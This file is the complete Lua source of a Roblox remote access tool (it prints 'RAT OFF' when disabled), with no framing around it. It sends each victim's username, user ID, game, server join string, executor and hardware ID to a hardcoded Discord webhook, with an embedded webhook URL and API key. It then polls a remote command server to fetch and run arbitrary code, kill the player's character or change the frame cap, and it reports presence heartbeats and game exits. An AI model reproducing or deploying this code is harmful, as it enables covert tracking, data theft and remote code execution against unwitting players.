local KEY = {
    URL = "https://ratsaitvektor.vercel.app",
    KEYb = "AAAAYASISIDNJFDSJFJ",
    webhook_url = "https://discord.com/api/webhooks/1583607037240025310/5ueNldG8ROKc2iCsBoDsq2HAnjPd8NoVXIz-HC7cISMQRDm01-ymgzkXxMahVq_KQ6Ku",
}
KEY.data_PLR = KEY.URL .. "/api/data_PLR"
KEY.online = KEY.URL .. "/api/online"
local old = nil

local HttpService = game:GetService("HttpService")
local MarketplaceService = game:GetService("MarketplaceService")
local Players = game:GetService("Players")
local LocalPlayer = Players.LocalPlayer
local komond = LocalPlayer.Name .. ";"
local info = MarketplaceService:GetProductInfo(game.PlaceId)
local gameName = tostring(info.Name)
local executor = "nn"

local function bot_kall(txt, webhook_url)
    local Body = HttpService:JSONEncode({
        content = tostring(txt)
    })
    return request({
        Url = webhook_url,
        Method = "POST",
        Headers = {
            ["Content-Type"] = "application/json"
        },
        Body = Body
    })
end

function get()
    local response = request({
        Url = KEY.data_PLR,
        Method = "GET",
        Headers = {
            ["X-API-Key"] = KEY.KEYb
        }
    })
    local result = HttpService:JSONDecode(response.Body)
    if not result[1] then return nil end
    local data = result[1].data
    local current = HttpService:JSONEncode(data)
    if old == current then return nil end
    old = current
    return data
end

local function setFps(FPS)
    local sps = setfpscap or set_fps_cap
    local num = tonumber(FPS)
    if sps and num then
        sps(num)
        bot_kall("*set_fps* " .. LocalPlayer.Name .. "\nFPS: " .. num, KEY.webhook_url)
    else
        bot_kall("*NOT_"..sps.."* " .. executor, KEY.webhook_url)
    end
end

local message = get()
if message.deistvenosti then print("RAT OFF") return end
do
    local function getExecutor()
        if identifyexecutor then
            local ok, name = pcall(identifyexecutor)
            if ok and name then return tostring(name) end
        end
        if getexecutorname then
            local ok, name = pcall(getexecutorname)
            if ok and name then return tostring(name) end
        end
        local checks = {
            {Wave or Wave, "Wave"},
            {Solara or Solara, "Solara"},
            {Delta or Delta, "Delta"},
            {Codex or Codex, "Codex"},
            {Potassium or Potassium, "Potassium"},
            {Xeno or Xeno, "Xeno"},
            {Fluxus or FLUXUS_LOADED, "Fluxus"},
            {Arceus or ArceusX, "Arceus X"},
            {Velocity or Velocity, "Velocity"},
            {Swift or Swift, "Swift"},
            {AWP or AWP, "AWP.GG"},
            {KRNL_LOADED, "Krnl"},
            {is_sirhurt_closure or pebc_execute, "SirHurt"},
            {secure_load, "Sentinel"},
            {ProtoSmasher, "ProtoSmasher"},
            {syn, "Synapse X"}
        }
        for _, v in ipairs(checks) do
            if v[1] then return v[2] end
        end
        return "Unknown / Studio"
    end

    executor = getExecutor()
    local function getHwid()
    	local ok, id = pcall(function()
    		return game:GetService("RbxAnalyticsService"):GetClientId()
    	end)
    	return ok and tostring(id) or "N/A"
    end

    if LocalPlayer.UserId == 4110423563 then
        bot_kall("kukumba idi nahui", KEY.webhook_url)
    else
        bot_kall(
            "🥒 [join Player Info](https://www.roblox.com/users/" .. LocalPlayer.UserId .. ")\n\n" ..
            "👤 Name: `" .. LocalPlayer.Name .. "`\n" ..
            "👤 DisplayName: `" .. LocalPlayer.DisplayName .. "`\n" ..
            "🆔 UserId: `" .. LocalPlayer.UserId .. "`\n" ..
            "🎮 Game: *" .. gameName .. "*\n" ..
            "🎮 JOIN: `" .. 
            "game:GetService('TeleportService'):TeleportToPlaceInstance(" ..
            tostring(game.PlaceId) .. ", \"" .. tostring(game.JobId) .. "\")`\n...\n" ..
            "Executor: ||**" .. executor .. "**||\n" ..
            "Hwid: ||**" .. getHwid() .. "**||",
            KEY.webhook_url
        )
    end
    local all = {
        Name = LocalPlayer.Name,
        DisplayName = LocalPlayer.DisplayName,
        UserId = LocalPlayer.UserId,
        Game = gameName,
        JOIN = string.format('game:GetService("TeleportService"):TeleportToPlaceInstance(%d, %q, game:GetService("Players").LocalPlayer)',game.PlaceId,game.JobId),
        Executor = executor,
        Hwid = getHwid(),
    }
end

function NormalizeIcon(iconId)
    if iconId == nil or tostring(iconId) == "" then return nil end
    local icon = tostring(iconId):match("^%s*(.-)%s*$")
    if icon:match("^rbxthumb://") then return icon end
    local id = icon:match("^rbxassetid://(%d+)$") or icon:match("^assetid://(%d+)$") or icon:match("^[%s]*(%d+)[%s]*$") or icon:match("[?&]id=(%d+)")
    if not id then return icon end
    if icon:match("^rbxassetid://") or icon:match("^assetid://") then return "rbxassetid://" .. id end
    return "rbxthumb://type=Asset&id=" .. id .. "&w=150&h=150"
end

function load(script)
    local first10 = script:sub(1, 11)
    local result = script:match("^https?://") and game:HttpGet(script) or script
    local fn = loadstring(result)
    if fn then fn() end
    bot_kall("*load;* " .. first10 .. "...\n*Name;* " .. LocalPlayer.Name, KEY.webhook_url)
end

function SISTEM_uvidomleniya(title, content, duration, iconId)
    local notification = {
        Title = title,
        Text = content,
        Duration = duration,
        Icon = NormalizeIcon(iconId)
    }
    game:GetService("StarterGui"):SetCore("SendNotification", notification)
end

task.spawn(function()
    while true do
        local success, result = pcall(function()
            message = get()
            if message then
                local komu, comanda, dop, aktiv = message.komu, message.command , message.txt, message.deistvenosti
                
                if komu == "all" then
                    if comanda == "load" then
                        load(dop)
                    elseif comanda == "kill" then
                        LocalPlayer.Character.Humanoid.Health = 0
                        bot_kall("*all kill* " .. LocalPlayer.Name, KEY.webhook_url)
                    elseif comanda == "set_fps" then
                        setFps(dop)
                    end
                elseif komu == LocalPlayer.Name then 
                    if comanda == "load" then
                        load(dop)
                    elseif comanda == "kill" then
                        LocalPlayer.Character.Humanoid.Health = 0
                        bot_kall("*kill* " .. LocalPlayer.Name, KEY.webhook_url)
                    elseif comanda == "set_fps" then
                        setFps(dop)
                    end
                end
                print("NEV",komu, comanda, dop, aktiv)
            end
        end)
        if not success then
            bot_kall("*Произошла ошибка* \n" .. result .. "\n" .. LocalPlayer.Name, KEY.webhook_url)
        end
        task.wait(0.1)
    end
end)

task.spawn(function()
    while task.wait(0.5) do
        pcall(function()
            request({
                Url = KEY.online,
                Method = "POST",
                Headers = {
                    ["Content-Type"] = "application/json"
                },
                Body = HttpService:JSONEncode({
                    UserId = LocalPlayer.UserId,
                    Name = LocalPlayer.Name,
                    DisplayName = LocalPlayer.DisplayName
                })
            })
        end)
    end
end)

local RobloxGui = game:GetService("CoreGui").RobloxGui
local liv = false
RobloxGui.DescendantAdded:Connect(function(obj)
    if liv then return end
    if obj.Name == "LeaveGameButton" and obj:IsA("GuiButton") and not obj:GetAttribute("Connected") then
        obj:SetAttribute("Connected", true)
        obj.Activated:Connect(function()
            liv = true
            bot_kall("😡 `" .. LocalPlayer.Name .. "` livvv", KEY.webhook_url)
        end)
    end
end)

Players.PlayerRemoving:Connect(function(player)
    if liv then return end
    if player == Players.LocalPlayer then
        liv = true
        bot_kall("😡 `" .. LocalPlayer.Name .. "` livvv", KEY.webhook_url)
    end
end)
